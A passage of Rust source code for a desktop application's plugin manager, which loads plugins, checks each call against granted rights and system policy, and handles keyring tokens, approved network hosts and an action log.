// SPDX-License-Identifier: GPL-3.0-or-later
//! The plugins in the application (see `plugin/` and `plugin_rt.rs`): loading the installed
//! plugins at start, their palette commands, snippets, host sources and status hints, and every
//! action they ask for, checked against the rights the user granted.
//!
//! The runtime thread starts only when at least one plugin is enabled. Every call goes through the
//! runtime with a timeout on a background thread; the answer comes back as `Msg::Reply` to the
//! window that started it. Typing into a pane takes the way of a snippet: one pane that is not
//! live gets the text at once, a live pane or several panes (broadcast) only after the live host
//! confirmation. Every action is written to the action log (never its content).
//!
//! A plugin of API 2 may answer with requests to the servers the user approved (the network
//! right): the call then runs as a fetch exchange (`plugin::exchange`) on its background thread,
//! through the HTTPS client (`plugin_net.rs`), until the plugin gives its answer. Turning a
//! plugin off, removing it or revoking a server ends its running exchanges (a request on its way
//! finishes, but nothing that comes back is used). A request
//! that is to carry the plugin's token gets it from the system keyring (`keyring.rs`) on that
//! thread; the token is never kept anywhere else, and removing the plugin removes it.
//!
//! What plugins publish in their data channels (`plugin::channels`) stays in memory on a board
//! the app keeps; every request of an API 2 plugin carries its own channels and the ones of other
//! plugins the user approved for it. A plugin that stops, is removed or loses the right to
//! publish takes its channels along.

use std::collections::{BTreeMap, BTreeSet};
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::{Arc, Mutex, OnceLock};
use std::time::{Duration, Instant};

use iced::Task;

use crate::broadcast::Origin;
use crate::i18n::{fill, tr};
use crate::plugin::actlog::{self, Entry, Outcome};
use crate::plugin::api::{self, Action, Call, Context, FetchFor, Output, OutputError, SendTo};
use crate::plugin::channels::{Board, PublishError, SharedBoard};
use crate::plugin::exchange::{self, Job, Note};
use crate::plugin::install::{self, Installed, Review};
use crate::plugin::limits::{Failures, RateLimit};
use crate::plugin::net::{Fetcher, HostEntry, SecretRef, TokenRule};
use crate::plugin::secret::{self, SecretError, SecretStore, SecretText, TokenState};
use crate::plugin::settings::{self as fields, Invalid, Values};
use crate::plugin::{self, CallError, Caller, Right, Sender};
use crate::plugin_rt::Runtime;
use crate::policy::Policy;
use crate::session::PaneId;
use crate::settings_plugins::{self, Request, RowState, Snapshot, TokenStatus};
use crate::{
    guard, hosts, palette_entries, rules, rules_app, session_state, settings_ui, snippets,
};
use crate::{ticker, updater};

#[cfg(test)]
mod compat;
pub(crate) mod file;
mod repos;
mod trusted;
use crate::{App, Message};

/// How long loading one module may take (compiling a large module in a debug build is slow).
const LOAD_TIMEOUT: Duration = Duration::from_secs(30);
/// How long a command, a snippets, a status or a refresh call may take (each call of a fetch
/// exchange).
const CALL_TIMEOUT: Duration = Duration::from_secs(5);
/// How often hints expire and status and refresh calls are due.
const TICK: Duration = Duration::from_secs(1);
/// Rule events per plugin: at most this many a minute.
const RULE_EVENTS_MAX: usize = 10;

/// A plugin's hint in the header of every window.
#[derive(Clone, Debug, PartialEq, Eq)]
pub(crate) struct Hint {
    pub(crate) text: String,
    /// "Plugin: <title>" (the tooltip): a plugin cannot pass its hint off as Patina's.
    pub(crate) tip: String,
    pub(crate) until: Instant,
}

/// What a call was for (the request itself is not kept: it may hold the screen).
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub(crate) enum Kind {
    Command,
    Snippets,
    Status,
    /// The periodic call of API 2 (no right of its own).
    Refresh,
    /// An event of one of the user's rules (see `rules_app.rs`).
    RuleEvent,
    /// The rules the plugin suggests (see `rules_suggest.rs`).
    Rules,
    /// A timer's call or the call after loading (API 3, no right of its own; `plugin::timer`).
    Timer,
    /// A sidebar's call (see `plugin_panel_app.rs`; its answers take their own way).
    Panel,
    /// A host source's call (`plugin::source`; its answers take their own way).
    Hosts,
    /// A click on one of its context menu entries (API 4, `plugin_extend_app.rs`).
    Menu(crate::plugin::extend::On),
    /// A card for a host name under the pointer (API 4; its answers take their own way).
    Hover,
    /// A click on a button of one of its cards (API 5, `plugin_extend_app.rs`): answered like a
    /// command.
    CardAction,
    /// The values the user asked it about in the IOC card (API 6, `iocs_app.rs`; its answers
    /// take their own way).
    Enrich,
}

impl Kind {
    fn right(self) -> Right {
        match self {
            Kind::Command => Right::Palette,
            Kind::Snippets => Right::Snippets,
            Kind::Status | Kind::Refresh | Kind::Timer => Right::Status,
            Kind::RuleEvent => Right::RuleEvents,
            Kind::Rules => Right::RuleSuggest,
            Kind::Panel => Right::Panel,
            Kind::Hosts => Right::Hosts,
            Kind::Menu(on) => on.right(),
            Kind::Hover | Kind::CardAction => Right::HoverHost,
            Kind::Enrich => Right::IocEnrich,
        }
    }

    /// The call `parse_output` checks the answer against.
    fn call(self) -> Call {
        match self {
            Kind::Command => Call::Command {
                id: String::new(),
                context: None,
            },
            Kind::Snippets => Call::Snippets,
            Kind::Status => Call::Status,
            Kind::Refresh => Call::Refresh,
            Kind::RuleEvent => Call::RuleEvent(Box::default()),
            Kind::Rules => Call::Rules,
            Kind::Timer => Call::Start,
            Kind::Panel => Call::Panel {
                panel: String::new(),
                event: plugin::ui::Event::Open,
            },
            Kind::Hosts => Call::Hosts,
            Kind::Menu(on) => Call::Menu {
                id: String::new(),
                on,
                live: false,
                selection: None,
                host: None,
            },
            Kind::Hover => Call::Hover {
                host: String::new(),
            },
            Kind::CardAction => Call::CardAction {
                action: String::new(),
                host: String::new(),
            },
            Kind::Enrich => Call::Enrich { iocs: Vec::new() },
        }
    }
}

#[derive(Clone, Debug)]
pub(crate) enum Msg {
    /// The installed plugins were read and the enabled ones loaded (at start, or after the
    /// switch "Plugins" was turned on).
    Loaded(u64, Arc<Startup>),
    /// The answer of plugin `plugin` to a call; `pane`: the pane that was active when a command
    /// was started; `load`: the load the call was started under (`Plugins::generation`).
    Reply {
        plugin: String,
        load: u64,
        kind: Kind,
        pane: Option<PaneId>,
        result: Result<Vec<u8>, CallError>,
    },
    /// Hints expire, status calls are due.
    Tick,
    /// A plugin file was read and checked for the install review started as number `u64`
    /// (`Plugins::review_generation`).
    Reviewed(u64, Arc<Result<Review, String>>),
    /// A plugin was installed or removed (its name, or why it failed).
    Changed(Arc<Result<String, String>>),
    /// A file was dropped on the window: a plugin file opens the install review.
    Dropped(PathBuf),
    /// Where the tokens of the plugins stand in the keyring (asked when the page shows them),
    /// by keyring slot, answering the query number `u64` (`Plugins::token_generation`).
    TokenStates(u64, Arc<Vec<(String, TokenStatus)>>),
    /// A token was saved (`saved`), removed or unlocked for plugin `plugin`, or why not.
    TokenDone {
        plugin: String,
        saved: bool,
        result: Arc<Result<(), String>>,
    },
    /// The repository file and the cached lists were read (at start).
    ReposLoaded(Arc<repos::Cached>),
    /// The lists were fetched (fetch number `generation`, at `at`; `daily`: by the daily check).
    Fetched {
        generation: u64,
        daily: bool,
        at: u64,
        results: Arc<Vec<(String, Result<plugin::repo::Index, plugin::repo::RepoError>)>>,
    },
    /// What "Check" found for a new repository (check number `u64`).
    Probed(
        u64,
        Arc<Result<plugin::repo::Probe, plugin::repo::RepoError>>,
    ),
    /// The daily check looks whether it is due.
    RepoTick,
    /// The save or open dialog of a plugin (API 3, `plugin_app/file.rs`).
    File(file::Msg),
    /// The answer of plugin `plugin` to a `hover` call for `host` (API 4,
    /// `plugin_extend_app.rs`), started under load `load`.
    Hovered {
        plugin: String,
        load: u64,
        host: String,
        result: Arc<Result<Vec<u8>, CallError>>,
    },
}

/// What loading found, made on a background thread.
#[derive(Debug, Default)]
pub(crate) struct Startup {
    runtime: Option<Runtime>,
    /// Each installed plugin, and whether it was loaded (`None`: not loaded, it is disabled or
    /// all plugins are off).
    plugins: Vec<(Installed, Option<Result<(), String>>)>,
    /// The values of the plugins' settings fields, by plugin (missing: the defaults).
    fields: BTreeMap<String, Fields>,
    problems: Vec<String>,
}

/// The values of a plugin's settings fields.
#[derive(Clone, Debug, Default)]
pub(crate) struct Fields {
    pub(crate) values: Values,
    /// Fields whose saved value was not valid (the default is used).
    pub(crate) problems: Vec<(String, Invalid)>,
    /// What its requests carry (`None`: it has no settings fields that are not secrets).
    json: Option<Arc<api::SettingsJson>>,
    /// A values file exists.
    pub(crate) file: bool,
}

impl Fields {
    /// `values` of a plugin with `manifest`.
    fn new(
        manifest: &plugin::manifest::Manifest,
        values: Values,
        problems: Vec<(String, Invalid)>,
        file: bool,
    ) -> Self {
        let json = manifest
            .has_plain_settings()
            .then(|| Arc::new(fields::to_json(&values)));
        Self {
            values,
            problems,
            json,
            file,
        }
    }

    /// The defaults of `manifest`.
    fn defaults(manifest: &plugin::manifest::Manifest) -> Self {
        Self::new(
            manifest,
            fields::defaults(&manifest.settings),
            Vec::new(),
            false,
        )
    }

    /// Read from the values file of `manifest`'s plugin below `config_home` (the defaults
    /// without one).
    fn load(manifest: &plugin::manifest::Manifest, config_home: Option<&Path>) -> Self {
        let Some(home) = config_home.filter(|_| !manifest.settings.is_empty()) else {
            return Self::defaults(manifest);
        };
        let path = fields::values_path(home, &manifest.name);
        let file = std::fs::symlink_metadata(&path).is_ok();
        let loaded = fields::load(&path, &manifest.settings);
        for (key, _) in &loaded.problems {
            log::warn!(
                "plugins: {}: the saved value of the setting “{key}” is not valid, the default is used",
                manifest.name
            );
        }
        Self::new(manifest, loaded.values, loaded.problems, file)
    }
}

/// Where a plugin stands.
#[derive(Clone, Debug, PartialEq, Eq)]
pub(crate) enum State {
    /// Switched off by the user (Settings → Plugins).
    Disabled,
    Running,
    /// Could not be loaded (the reason, shown in the settings).
    Failed(String),
    /// Stopped after repeated errors until Patina starts again or it is enabled anew.
    Suspended,
}

pub(crate) struct Plugin {
    pub(crate) installed: Installed,
    pub(crate) state: State,
    pub(crate) failures: Failures,
    sends: RateLimit,
    status: RateLimit,
    /// A command is running (one at a time per plugin).
    pub(crate) busy: bool,
    /// The running command is the `file` call of a dialog the user cancelled: its answer may
    /// not ask for a file again.
    pub(crate) file_declined: bool,
    /// A status call is out.
    status_busy: bool,
    /// When the next status call is due (plugins with a status interval).
    next_status: Option<Instant>,
    /// A refresh call is out.
    refresh_busy: bool,
    /// When the next refresh call is due (API 2 plugins with a refresh interval).
    next_refresh: Option<Instant>,
    /// A rule event is out (one at a time; the ones that come meanwhile are dropped).
    rule_busy: bool,
    /// Rule events it gets: at most [`RULE_EVENTS_MAX`] a minute.
    rule_events: RateLimit,
    /// Its network requests a minute, shared by all its calls.
    net_limit: Arc<Mutex<RateLimit>>,
    /// Set to end the running fetch exchanges (replaced by a fresh one each time).
    cancel: Arc<AtomicBool>,
    /// The snippets the plugin offers (its answer to the snippets call).
    pub(crate) snippets: Vec<snippets::Snippet>,
    /// The rules the plugin suggests (its answer to the rules call).
    pub(crate) rule_suggestions: Vec<crate::rules_suggest::Suggestion>,
    /// The values of its settings fields.
    pub(crate) fields: Fields,
    /// Its header element and the limits of its notices (API 3, see `plugin_display_app.rs`).
    pub(crate) display: crate::plugin_display_app::PluginDisplay,
    /// Its timers (API 3) and whether a timer's call (or the start call) is out.
    pub(crate) timers: crate::plugin::timer::Timers,
    timer_busy: bool,
    /// What it adds to the interface (API 4: cards, badges).
    pub(crate) ext: crate::plugin_extend_app::PluginExt,
}

impl Plugin {
    fn new(installed: Installed, state: State) -> Self {
        let api = installed.manifest.api;
        Self {
            fields: Fields::defaults(&installed.manifest),
            installed,
            state,
            failures: Failures::default(),
            sends: RateLimit::sends(),
            status: RateLimit::status(),
            busy: false,
            file_declined: false,
            status_busy: false,
            next_status: None,
            refresh_busy: false,
            next_refresh: None,
            rule_busy: false,
            rule_events: RateLimit::new(RULE_EVENTS_MAX, Duration::from_secs(60)),
            net_limit: Arc::new(Mutex::new(RateLimit::network_for(api))),
            cancel: Arc::new(AtomicBool::new(false)),
            snippets: Vec::new(),
            rule_suggestions: Vec::new(),
            display: Default::default(),
            timers: Default::default(),
            timer_busy: false,
            ext: Default::default(),
        }
    }

    pub(crate) fn name(&self) -> &str {
        self.installed.name()
    }

    /// The title in the user's language.
    pub(crate) fn title(&self) -> &str {
        self.installed.manifest.title_in(crate::i18n::language())
    }

    /// Running, the user granted `right`, and the system policy does not deny it.
    pub(crate) fn may(&self, right: Right) -> bool {
        self.state == State::Running
            && self.installed.has(right)
            && crate::policy::current().right_allowed(right)
    }

    /// May suggest rules: the right, and the system policy allows rules from plugins.
    pub(crate) fn may_suggest_rules(&self) -> bool {
        self.may(Right::RuleSuggest) && crate::policy::current().plugin_rules_allowed()
    }

    fn sender(&self) -> Sender {
        Sender {
            name: self.name().to_owned(),
            title: self.title().to_owned(),
        }
    }

    /// The servers its requests may go to now (none unless it runs with the network right):
    /// those the user approved and the system policy allows.
    fn approved_hosts(&self) -> Vec<HostEntry> {
        if !self.may(Right::Network) {
            return Vec::new();
        }
        let policy = crate::policy::current();
        self.installed
            .manifest
            .network
            .iter()
            .filter(|host| self.installed.grants.hosts.contains(&host.id()))
            .filter(|host| policy.network_target_allowed(&host.name, host.port))
            .cloned()
            .collect()
    }

    /// The channels its requests carry: its own and, with the right `channel.read`, the approved
    /// ones of other plugins (none for a plugin of API 1 or one that does not run).
    pub(crate) fn readable(&self) -> BTreeSet<String> {
        let manifest = &self.installed.manifest;
        if manifest.api < 2 || self.state != State::Running {
            return BTreeSet::new();
        }
        let mut readable: BTreeSet<String> = manifest.published().into_iter().collect();
        if self.may(Right::ChannelRead) {
            readable.extend(self.installed.grants.reads.iter().cloned());
        }
        readable
    }

    /// What of a rule event the plugin may see: the command and the values only with the right
    /// to read the screen (they come from it); `None` for the data of a channel it may not read.
    fn rule_event_for(&self, mut event: api::RuleEvent) -> Option<api::RuleEvent> {
        if !self.may(Right::ScreenRead) {
            event.command = None;
            event.values.clear();
        }
        match &event.channel {
            Some(channel) if !self.readable().contains(channel) => None,
            _ => Some(event),
        }
    }

    /// Ends its running fetch exchanges; later calls get a fresh flag.
    fn cancel_exchanges(&mut self) {
        self.cancel.store(true, Ordering::Relaxed);
        self.cancel = Arc::new(AtomicBool::new(false));
    }

    /// The right a failed call is logged with (a refresh call has none of its own).
    fn log_right(&self, kind: Kind) -> Right {
        match kind {
            Kind::Refresh | Kind::Timer if self.installed.has(Right::Network) => Right::Network,
            _ => kind.right(),
        }
    }
}

/// The HTTPS client, made on the first request (on the background thread of that call).
#[cfg(not(test))]
fn new_fetcher() -> Arc<dyn Fetcher> {
    Arc::new(crate::plugin_net::Net::new())
}

/// Tests never reach the network: without a fake of their own every request fails.
#[cfg(test)]
fn new_fetcher() -> Arc<dyn Fetcher> {
    Arc::new(tests::Offline)
}

/// The keyring of the session (nothing is connected before an operation needs it).
#[cfg(not(test))]
fn new_store() -> Arc<dyn SecretStore> {
    Arc::new(crate::keyring::Keyring::session())
}

/// Tests never reach the user's keyring: without a store of their own there is none.
#[cfg(test)]
fn new_store() -> Arc<dyn SecretStore> {
    Arc::new(secret::MemoryStore::missing())
}

/// What the page shows for the answer of the keyring.
fn token_status(state: Result<TokenState, SecretError>) -> TokenStatus {
    match state {
        Ok(TokenState::Set) => TokenStatus::Set,
        Ok(TokenState::NotSet) => TokenStatus::NotSet,
        Ok(TokenState::Locked) | Err(SecretError::Locked) => TokenStatus::Locked,
        Err(SecretError::Unavailable) => TokenStatus::NoKeyring,
        Err(error @ SecretError::Failed(_)) => TokenStatus::Failed(error.message()),
    }
}

/// Why no plugin runs at all (the safe mode, or the switch "Plugins" is off).
pub(crate) use crate::settings_plugins::Off;

/// A plugin of an export file in the install review (see `transfer_app`).
#[derive(Clone, Debug, Default, PartialEq, Eq)]
pub(crate) struct FromImport {
    /// The rights the other device granted: these are ticked in the review (the review is the
    /// one confirmation), the others are not.
    pub(crate) granted: BTreeSet<Right>,
    /// The servers the other device approved: ticked in the review like the rights.
    pub(crate) hosts: BTreeSet<String>,
    /// The channels the other device let it read: of these, the ones on by default stay on.
    pub(crate) reads: BTreeSet<String>,
    /// How many plugins of the import wait for the review after this one.
    pub(crate) waiting: usize,
}

/// The plugins of the app.
#[derive(Default)]
pub(crate) struct Plugins {
    /// The worker thread, while at least one plugin is loaded.
    runtime: Option<Runtime>,
    /// What the calls go to (the runtime; tests put a fake in its place).
    caller: Option<Arc<dyn Caller>>,
    pub(crate) list: Vec<Plugin>,
    /// Problems reading the plugins folder (shown in the settings).
    pub(crate) problems: Vec<String>,
    pub(crate) off: Option<Off>,
    /// The action log (opened with the first plugin that is loaded).
    pub(crate) log: Option<actlog::Shared>,
    /// The HTTPS client for plugin requests, made when the first one is due.
    net: Arc<OnceLock<Arc<dyn Fetcher>>>,
    /// Where the tokens are (the keyring; tests put a fake in its place).
    secrets: Arc<OnceLock<Arc<dyn SecretStore>>>,
    /// What exchanges left for the user to hear of (plugin, note), until it is shown.
    notes: Arc<Mutex<Vec<(String, Note)>>>,
    /// How the host sources' calls ended, until they are counted.
    host_outcomes: plugin::source::Outcomes,
    /// The notes shown in this session: each once per plugin (again after its token changed).
    notes_shown: BTreeSet<(String, Note)>,
    /// Where the tokens stand, by keyring slot (for the page).
    token_states: BTreeMap<String, TokenStatus>,
    /// The keyring was asked since the page showed up.
    tokens_checked: bool,
    /// Counts the keyring queries about the tokens; the answer of an older one is dropped (it
    /// could tell a state from before a token change).
    pub(crate) token_generation: u64,
    /// The title of the plugin being installed that asks for a token (for a notice).
    token_notice: Option<String>,
    /// Where the plugins are installed (`None`: no home, or tests).
    pub(crate) data_dir: Option<PathBuf>,
    /// Where the values of the settings fields are saved (`None`: no home, or tests; then they
    /// are kept in memory only).
    pub(crate) config_home: Option<PathBuf>,
    /// Counts the loads; the answer of an older one is dropped, and so is a call's reply that
    /// was started before the latest load.
    pub(crate) generation: u64,
    /// Grants or the values of settings fields were changed since the latest load started: what
    /// it read is stale.
    grants_changed: bool,
    /// The plugin file waiting for the user's decision (the install review).
    pub(crate) review: Option<Review>,
    /// Why the last plugin file could not be installed (shown with the review).
    pub(crate) review_error: Option<String>,
    /// A plugin file is being read and checked for the review.
    pub(crate) inspecting: bool,
    /// The reviewed plugin comes from an export file.
    pub(crate) imported: Option<FromImport>,
    /// Counts the reviews started: the result of one that a newer review replaced while it was
    /// read (a plugin file opened during the review of an imported plugin) is dropped.
    pub(crate) review_generation: u64,
    /// The data channels of the running plugins (memory only).
    board: SharedBoard,
    /// The plugin repositories (`plugin_app/repos.rs`).
    pub(crate) repos: repos::Repos,
}

impl Plugins {
    /// No plugin, nothing started (tests, and until `App::start_plugins`).
    pub(crate) fn none() -> Self {
        Self::default()
    }

    pub(crate) fn find(&self, name: &str) -> Option<&Plugin> {
        self.list.iter().find(|plugin| plugin.name() == name)
    }

    pub(crate) fn find_mut(&mut self, name: &str) -> Option<&mut Plugin> {
        self.list.iter_mut().find(|plugin| plugin.name() == name)
    }

    /// Plugin `name` if it runs.
    pub(crate) fn find_running(&self, name: &str) -> Option<&Plugin> {
        self.find(name)
            .filter(|plugin| plugin.state == State::Running)
    }

    /// [`Plugins::find_running`], to change.
    pub(crate) fn find_running_mut(&mut self, name: &str) -> Option<&mut Plugin> {
        self.find_mut(name)
            .filter(|plugin| plugin.state == State::Running)
    }

    /// Whether the runtime thread runs.
    #[cfg(test)]
    pub(crate) fn running(&self) -> bool {
        self.runtime.is_some() || self.caller.is_some()
    }

    pub(crate) fn record(
        &self,
        plugin: &str,
        right: Right,
        pane: Option<PaneId>,
        outcome: Outcome,
    ) {
        self.record_count(plugin, right, pane, outcome, None);
    }

    /// The data channels (a lock left poisoned by a panic is taken over: the board holds plain
    /// data that stays consistent).
    fn board(&self) -> std::sync::MutexGuard<'_, Board> {
        self.board
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner)
    }

    /// The channels `plugin` may read now, for its request; channels of other plugins with
    /// data it did not get before are logged (`channel.read`, their number).
    fn channels_for(&self, plugin: &Plugin) -> plugin::channels::Channels {
        plugin::channels::read_for(&self.board, plugin.name(), &plugin.readable(), |new| {
            self.record_count(
                plugin.name(),
                Right::ChannelRead,
                None,
                Outcome::Ok,
                Some(new),
            );
        })
    }

    fn record_count(
        &self,
        plugin: &str,
        right: Right,
        pane: Option<PaneId>,
        outcome: Outcome,
        count: Option<usize>,
    ) {
        actlog::record_now(self.log.as_ref(), plugin, right, pane, outcome, count);
    }

    /// Tests: these plugins run, answering through `caller`.
    #[cfg(test)]
    pub(crate) fn with(list: Vec<Installed>, caller: Arc<dyn Caller>) -> Self {
        Self {
            caller: Some(caller),
            list: list
                .into_iter()
                .map(|installed| Plugin::new(installed, State::Running))
                .collect(),
            log: Some(actlog::ActionLog::open(None).shared()),
            ..Self::default()
        }
    }

    /// The keyring.
    fn store(&self) -> Arc<dyn SecretStore> {
        self.secrets.get_or_init(new_store).clone()
    }

    /// Tests: `store` in place of the keyring.
    #[cfg(test)]
    pub(crate) fn set_store(&mut self, store: Arc<dyn SecretStore>) {
        self.secrets = Arc::new(OnceLock::from(store));
    }

    /// Tests: as [`Plugins::with`], with `fetcher` in place of the HTTPS client.
    #[cfg(test)]
    pub(crate) fn with_fetcher(
        list: Vec<Installed>,
        caller: Arc<dyn Caller>,
        fetcher: Arc<dyn Fetcher>,
    ) -> Self {
        Self {
            net: Arc::new(OnceLock::from(fetcher)),
            ..Self::with(list, caller)
        }
    }
}

/// `PATINA_NO_PLUGINS=1` asks for the safe mode.
pub(crate) fn env_safe_mode(value: Option<&str>) -> bool {
    value.is_some_and(|value| value.trim() == "1")
}

/// Reads the installed plugins and, with `load`, loads the enabled ones that `policy` allows;
/// the runtime starts only for them. A plugin the policy does not allow is listed, never loaded
/// (a plugin allowed by its key still has its signature checked with that key when it loads).
fn startup(data_dir: &Path, config_home: Option<&Path>, load: bool, policy: &Policy) -> Startup {
    let (installed, mut problems) = install::list(data_dir);
    let mut startup = Startup::default();
    let allowed = |plugin: &Installed| policy.plugin_allowed(plugin.name(), plugin.key.as_deref());
    if load
        && installed
            .iter()
            .any(|plugin| plugin.grants.enabled && allowed(plugin))
    {
        match Runtime::start() {
            Ok(runtime) => startup.runtime = Some(runtime),
            Err(err) => problems.push(fill(
                tr("The plugin runtime could not start: {error}"),
                &[("error", &err.to_string())],
            )),
        }
    }
    let keys = install::read_keys(data_dir).unwrap_or_default();
    for plugin in installed {
        let loaded = match (
            &startup.runtime,
            load && plugin.grants.enabled && allowed(&plugin),
        ) {
            (Some(runtime), true) => Some(install::load_wasm(&plugin, &keys).and_then(|wasm| {
                let api = plugin.manifest.api;
                // API 3: the plugin's key-value store (read with its first use).
                let kv = (api >= 3).then(|| {
                    plugin::store::open(data_dir, plugin.name(), policy.plugin_store_limit())
                });
                runtime.load_with(plugin.name(), wasm, LOAD_TIMEOUT, api, kv)
            })),
            (None, true) => Some(Err(tr("The plugin runtime is not running.").to_owned())),
            (_, false) => None,
        };
        startup.fields.insert(
            plugin.name().to_owned(),
            Fields::load(&plugin.manifest, config_home),
        );
        startup.plugins.push((plugin, loaded));
    }
    startup.problems = problems;
    startup
}

/// Ticks while a hint is shown or a status call can become due.
fn plugin_ticks() -> impl iced::futures::Stream<Item = Message> {
    ticker::every(TICK, || Message::Plugin(Msg::Tick))
}

/// The first line of `text` as the confirmation shows it ("…" when more follows).
fn first_line(text: &str) -> String {
    let mut lines = text.lines();
    let first = lines.next().unwrap_or_default();
    if lines.next().is_some() || text.trim_end_matches('\n').contains('\n') {
        format!("{first} …")
    } else {
        first.to_owned()
    }
}

impl App {
    /// Reads the installed plugins at start and loads the enabled ones (in the background),
    /// unless the safe mode or the setting says no (then they are only listed).
    pub(crate) fn start_plugins(&mut self, safe_mode: bool) -> Task<Message> {
        self.plugins.data_dir = plugin::data_dir();
        self.plugins.config_home = fields::config_home();
        if !crate::policy::current().plugins_allowed() {
            log::info!("plugins: off by the system policy, no plugin is loaded");
            self.plugins.off = Some(Off::Policy);
        } else if safe_mode {
            log::info!("plugins: safe mode, no plugin is loaded");
            self.plugins.off = Some(Off::SafeMode);
        } else if !self.settings.plugins.enabled {
            self.plugins.off = Some(Off::Setting);
        }
        Task::batch([self.reload_plugins(), self.repos_start()])
    }

    /// Stops every plugin, then reads the plugins folder again and loads the enabled plugins on
    /// a background thread (only lists them while plugins are off).
    pub(crate) fn reload_plugins(&mut self) -> Task<Message> {
        self.stop_plugins();
        self.plugins.generation += 1;
        self.plugins.grants_changed = false;
        let Some(dir) = self.plugins.data_dir.clone() else {
            return Task::none();
        };
        let load = self.plugins.off.is_none();
        let generation = self.plugins.generation;
        let config_home = self.plugins.config_home.clone();
        // The loading thread gets the policy of this one (tests set theirs per thread).
        let policy = crate::policy::current().clone();
        Task::perform(
            updater::blocking(move || startup(&dir, config_home.as_deref(), load, &policy)),
            move |result| {
                Message::Plugin(Msg::Loaded(
                    generation,
                    Arc::new(result.unwrap_or_default()),
                ))
            },
        )
    }

    /// The switch "Plugins" changed: everything stops, or the plugins are loaded again.
    pub(crate) fn sync_plugins_setting(&mut self) -> Task<Message> {
        let enabled = self.settings.plugins.enabled;
        match self.plugins.off {
            Some(Off::Setting) if enabled => {
                self.plugins.off = None;
                self.reload_plugins()
            }
            None if !enabled => {
                self.plugins.off = Some(Off::Setting);
                self.stop_plugins();
                Task::none()
            }
            // The safe mode and the system policy keep plugins off whatever the switch says.
            _ => Task::none(),
        }
    }

    /// Unloads every plugin and ends the runtime thread (its last handle goes); the list stays
    /// for the settings, every plugin in it disabled.
    pub(crate) fn stop_plugins(&mut self) {
        self.plugins.runtime = None;
        self.plugins.caller = None;
        for plugin in &mut self.plugins.list {
            plugin.cancel.store(true, Ordering::Relaxed);
            let installed = plugin.installed.clone();
            let fields = std::mem::take(&mut plugin.fields);
            *plugin = Plugin::new(installed, State::Disabled);
            plugin.fields = fields;
        }
        *self.plugins.board() = Board::default();
        for win in self.windows_mut() {
            win.plugin_hint = None;
        }
        self.sync_plugin_items(Instant::now());
    }

    pub(crate) fn plugin_message(&mut self, message: Msg) -> Task<Message> {
        self.plugin_host_outcomes();
        let task = self.plugin_message_inner(message);
        self.plugin_show_notes();
        self.plugin_page_refresh();
        self.sync_plugin_items(Instant::now());
        Task::batch([task, self.plugin_token_check()])
    }

    /// Counts how the host sources' calls ended, as for every other call of a plugin: a good
    /// answer starts the count of failures again, the plugin's own failures suspend it.
    pub(crate) fn plugin_host_outcomes(&mut self) {
        let outcomes = std::mem::take(
            &mut *self
                .plugins
                .host_outcomes
                .lock()
                .unwrap_or_else(|poisoned| poisoned.into_inner()),
        );
        for (name, outcome) in outcomes {
            match outcome {
                None => {
                    if let Some(plugin) = self.plugins.find_running_mut(&name) {
                        plugin.failures.record(false);
                    }
                }
                Some((message, failure)) => {
                    let failure = failure && self.plugins.find_running(&name).is_some();
                    let _ = self.plugin_failed(&name, Kind::Hosts, None, &message, failure);
                }
            }
        }
    }

    /// Tells the user what the exchanges noted (each note once per plugin and session).
    fn plugin_show_notes(&mut self) {
        let notes: Vec<(String, Note)> = std::mem::take(
            &mut *self
                .plugins
                .notes
                .lock()
                .unwrap_or_else(|poisoned| poisoned.into_inner()),
        );
        for (name, note) in notes {
            let Some(title) = self
                .plugins
                .find(&name)
                .map(|plugin| plugin.title().to_owned())
            else {
                continue;
            };
            if !self.plugins.notes_shown.insert((name, note)) {
                continue;
            }
            let text = match note {
                Note::SecretMissing => tr("Plugin “{plugin}” needs its token: Settings → Plugins."),
                Note::SecretLocked => tr("Plugin “{plugin}” cannot use its token: the keyring is locked. Unlock it in Settings → Plugins."),
                Note::KeyringMissing => tr("Plugin “{plugin}” cannot use a token: no system keyring (Secret Service) found."),
                Note::KeyringFailed => tr("Plugin “{plugin}” could not read its token from the system keyring."),
            };
            self.add_notice(fill(text, &[("plugin", &title)]));
        }
    }

    /// Asks the keyring in the background where the tokens stand, once each time the Plugins
    /// page shows up (and after every change of a token or the list).
    pub(crate) fn plugin_token_check(&mut self) -> Task<Message> {
        if !self.plugin_page_shown() {
            self.plugins.tokens_checked = false;
            return Task::none();
        }
        if self.plugins.tokens_checked {
            return Task::none();
        }
        self.plugins.tokens_checked = true;
        // Counted before anything is asked, so an older answer still on its way is dropped.
        self.plugins.token_generation += 1;
        let generation = self.plugins.token_generation;
        let asked: Vec<(String, String)> = self
            .plugins
            .list
            .iter()
            .flat_map(|plugin| {
                let key = secret::key_attr(plugin.installed.key.as_deref());
                plugin
                    .installed
                    .manifest
                    .token_slots()
                    .into_iter()
                    .map(move |slot| (slot, key.clone()))
            })
            .collect();
        if asked.is_empty() {
            return Task::none();
        }
        let store = self.plugins.store();
        Task::perform(
            updater::blocking(move || {
                asked
                    .into_iter()
                    .map(|(slot, key)| {
                        let status = token_status(store.state(&slot, &key));
                        (slot, status)
                    })
                    .collect::<Vec<_>>()
            }),
            move |states| {
                Message::Plugin(Msg::TokenStates(
                    generation,
                    Arc::new(states.unwrap_or_default()),
                ))
            },
        )
    }

    fn plugin_message_inner(&mut self, message: Msg) -> Task<Message> {
        match message {
            Msg::Hovered {
                plugin,
                load,
                host,
                result,
            } => self.plugin_hovered(&plugin, load, host, &result),
            Msg::ReposLoaded(cached) => {
                self.repos_loaded(&cached);
                Task::none()
            }
            Msg::Fetched {
                generation,
                daily,
                at,
                results,
            } => {
                self.repo_fetched(generation, daily, at, &results);
                Task::none()
            }
            Msg::Probed(generation, result) => {
                self.repo_probed(generation, &result);
                Task::none()
            }
            Msg::RepoTick => self.repo_tick(),
            Msg::File(message) => self.plugin_file_message(message),
            Msg::Loaded(generation, startup) => {
                // An older load (the plugins were reloaded meanwhile) is dropped.
                if generation != self.plugins.generation {
                    return Task::none();
                }
                // The user changed grants or saved settings while this load read them (a revoked
                // server or right, or the old values, would come back): they are read again.
                if self.plugins.grants_changed {
                    return self.reload_plugins();
                }
                self.plugins_loaded(&startup)
            }
            Msg::Reply {
                plugin,
                load,
                kind,
                pane,
                result,
            } => {
                // Started before the latest load: it belongs to a plugin object that is gone.
                if load != self.plugins.generation {
                    return Task::none();
                }
                self.plugin_reply(&plugin, kind, pane, result)
